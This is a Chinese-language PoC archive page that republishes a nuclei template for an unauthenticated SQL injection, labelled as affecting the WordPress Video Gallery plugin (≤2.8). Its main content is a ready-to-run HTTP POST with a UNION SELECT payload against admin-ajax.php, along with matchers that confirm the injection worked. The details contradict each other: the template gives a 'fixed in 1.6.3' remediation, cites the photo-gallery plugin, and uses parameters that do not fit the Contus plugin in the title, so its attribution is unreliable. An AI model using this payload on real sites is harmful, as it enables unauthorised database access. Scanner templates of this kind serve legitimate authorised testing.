---
title: 'contus-video-gallery-sqli: WordPress Video Gallery <= 2.8 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Video Gallery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/contus-video-gallery-sqli.yaml
biupoc_url: https://poc.biu.life/ti/TQDrFCwyTYGTwoB0CHqUTunxcaWpED73rfaHlezVS7SzqrvcEaLZEmQ0kpdMyBbq3rrFdzmRf5_CqcRkVtpVr-WvJY1mZLUc3L4jwLqPoDhzvHzp6MJlMJxV
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/contus-video-gallery/wordpress-video-gallery-28-sql-injection
- https://wpscan.com/vulnerability/b625aee5-8fd1-4f3e-9a9c-d41bdec13243/
- https://www.exploit-db.com/exploits/36751
- https://www.homelab.it/index.php/2015/04/13/wordpress-video-gallery-2-8-sql-injection-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2015-2065
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wordpress-video-gallery-sql-injection-2-8/
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/wp_contus_video_gallery_sqli/
- https://wpscan.com/plugin/contus-video-gallery/
- https://seguridadwp.es/vulnerabilidades-wp/2015/04/contus-video-gallery-sqli-2-8-1-84aa6b1a
---

# contus-video-gallery-sqli: WordPress Video Gallery <= 2.8 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TQDrFCwyTYGTwoB0CHqUTunxcaWpED73rfaHlezVS7SzqrvcEaLZEmQ0kpdMyBbq3rrFdzmRf5_CqcRkVtpVr-WvJY1mZLUc3L4jwLqPoDhzvHzp6MJlMJxV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Video Gallery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The plugin does not sanitise and escape a parameter before using it in a SQL statement via an AJAX action (available to unauthenticated users), leading to an SQL injection.

## PoC

```yaml
id: contus-video-gallery-sqli

info:
  name: WordPress Video Gallery <= 2.8 - SQL Injection
  author: theamanrawat
  severity: critical
  description: |
    The plugin does not sanitise and escape a parameter before using it in a SQL statement via an AJAX action (available to unauthenticated users), leading to an SQL injection.
  remediation: Fixed in version 1.6.3
  reference:
    - https://wpscan.com/vulnerability/b625aee5-8fd1-4f3e-9a9c-d41bdec13243
    - https://wordpress.org/plugins/photo-gallery/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: sqli,wpscan,wordpress,contus-video-gallery,unauth,vuln
variables:
  num: '999999999'

http:
  - raw:
      - |
        @timeout: 10s
        POST /wp-admin/admin-ajax.php?image_id=123 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        action=GalleryBox&filter_tag=1)" union select * from (select 123)a1 join (select 2)a2 join (select 3)a3 join (select 2)a4 join (select 2)a5  join (select 2)a6 join (select 2)a7 join (select 2)a8 join (select 2)a9 join (select 2)a10 join (select 2)a11 join (select 2)a12 join (select 2)a13 join (select 2)a14 join (select 2)a15 join (select 2)a16 join (select 2)a17 join (select 2)a18 join (select version())a19 join (select md5({{num}}))a20 join (select 2)a21 join (select 2)a22 join (select 2)a23-- -

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "c8c605999f3d8352d7bb792cf3fdb25b"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100951c90876646b7c94d7cb59579be5ff70ea95f1a0a3b74cbbb07abed766a211d022100feeb4e817c168b2bc3639340ee8bffe3fddce1f3a86b169b99c1362db827392b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_contus-video-gallery-sqli-wordpress-video-gallery-2-8-sql-injection.yaml`](../../pocs/2025/2025_contus-video-gallery-sqli-wordpress-video-gallery-2-8-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/contus-video-gallery-sqli.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/contus-video-gallery/wordpress-video-gallery-28-sql-injection
- https://wpscan.com/vulnerability/b625aee5-8fd1-4f3e-9a9c-d41bdec13243/
- https://www.exploit-db.com/exploits/36751
- https://www.homelab.it/index.php/2015/04/13/wordpress-video-gallery-2-8-sql-injection-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2015-2065
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wordpress-video-gallery-sql-injection-2-8/
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/wp_contus_video_gallery_sqli/
- https://wpscan.com/plugin/contus-video-gallery/
- https://seguridadwp.es/vulnerabilidades-wp/2015/04/contus-video-gallery-sqli-2-8-1-84aa6b1a
